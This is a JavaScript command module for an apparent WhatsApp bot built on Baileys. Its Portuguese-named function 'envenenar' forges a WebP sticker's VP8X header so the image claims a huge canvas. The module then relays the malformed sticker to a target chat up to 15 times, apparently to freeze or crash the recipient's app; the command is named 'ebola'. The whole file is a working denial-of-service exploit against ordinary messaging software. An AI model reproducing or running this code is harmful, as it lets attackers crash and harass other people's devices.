import { createHash, randomBytes } from "node:crypto";
import { readFileSync } from "node:fs";
import { PREFIX } from "../../../config.js";
import { DangerError } from "../../../errors/index.js";
import { executarTrava, novoId, numero, sleep } from "../../../utils/travaLib.js";

let buffer = null;

function carregar() {
  if (buffer) return buffer;
  try {
    buffer = readFileSync(new URL("../../../../assets/stickers/trava.webp", import.meta.url));
  } catch {
    throw new DangerError("Falta assets/stickers/trava.webp.");
  }
  return buffer;
}

function envenenar(origem, dim) {
  const b = Buffer.from(origem);
  const d = Math.min(dim, 16777216) - 1;
  const vp8x = b.indexOf("VP8X");

  if (vp8x >= 0) {
    b.writeUIntLE(d, vp8x + 12, 3);
    b.writeUIntLE(d, vp8x + 15, 3);
    return b;
  }

  const chunk = Buffer.alloc(18);
  chunk.write("VP8X", 0);
  chunk.writeUInt32LE(10, 4);
  chunk[8] = 0x10;
  chunk.writeUIntLE(d, 12, 3);
  chunk.writeUIntLE(d, 15, 3);

  const saida = Buffer.concat([b.subarray(0, 12), chunk, b.subarray(12)]);
  saida.writeUInt32LE(saida.length - 8, 4);
  return saida;
}

const mod = {
  slug: "ebola",
  nome: "ebola",
  async run(sock, jid, opts = {}) {
    const { prepareWAMessageMedia } = await import("baileys");
    const dim = numero(opts, "dim", 16384);
    const rep = Math.min(numero(opts, "rep", 3), 15);
    const payload = envenenar(carregar(), dim);

    let up;
    try {
      up = await prepareWAMessageMedia({ sticker: payload }, { upload: sock.waUploadToServer });
    } catch {
      up = await prepareWAMessageMedia({ sticker: carregar() }, { upload: sock.waUploadToServer });
    }

    for (let i = 0; i < rep; i++) {
      await sock.relayMessage(
        jid,
        {
          messageContextInfo: { messageSecret: randomBytes(32) },
          stickerMessage: {
            ...up.stickerMessage,
            width: dim,
            height: dim,
            isAnimated: true,
            fileLength: payload.length,
            fileSha256: createHash("sha256").update(payload).digest(),
            stickerSentTs: Date.now(),
          },
        },
        { messageId: novoId() }
      );
      if (i < rep - 1) await sleep(300);
    }
  },
};

export default {
  name: "ebola",
  description: "Sticker com canvas WebP envenenado, em série.",
  commands: ["ebola", "trava-ebola"],
  usage: `${PREFIX}trava ebola --rep 3`,
  handle: (ctx) => executarTrava(ctx, mod),
};